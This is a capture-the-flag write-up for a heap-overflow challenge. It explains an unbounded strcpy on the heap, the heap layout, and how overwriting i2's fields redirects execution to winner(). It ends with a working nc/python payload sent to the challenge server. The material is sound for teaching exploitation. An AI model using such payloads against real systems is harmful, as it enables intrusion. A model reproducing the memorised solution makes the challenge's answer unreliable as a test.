## Heap Havoc<br><small><small style="color : grey">Binary Exploitation</small></small>

### Description
A seemingly harmless program takes two names as arguments, but there's a catch. Each name is copied onto the heap without a length check, so overflowing one reaches whatever the allocator placed after it — and from there you can redirect execution to a hidden part of the binary that prints the flag. You can download the program file here
and source code
.

### To Summarize
There is a ***buffer overflow*** vulnerability is in this unbounded [***strcpy(i1->name, argv[1]);***](./vuln.c#53)

Since the PIE is disabled in the file. We can get the address of winner() and use it in the input.

The heap structure looks roughly like this:
```
i1 internet struct  (12+padding)
-------------------
i1 char name[8]     (8+padding)
-------------------
i2 internet struct  (12+padding)
-------------------
i2 char name[8]     (8+padding)
``` 

So we need to craft an input that overwrites the callback variable of internet struct i2. 

### Input Format:
- 8 bytes **i1's** `name[8]`
- 8 bytes `malloc()` padding
- 4 bytes `i2->priority`
- 4 bytes `i2->name` address *(make it any writable memory addr)(I used .bss)*
- 4 bytes `winner()` address
- some small space seperated value for **i2's** `name[8]`


### Solution
```bash
nc chatelaine.cylabacademy.net 14648 <<< $(python -c 'import sys;sys.stdout.buffer.write(b"A"*16+b"B"*4+b"\x40\xc0\x04\x08"+b"\x06\x92\x04\x08"+b" cake")'
```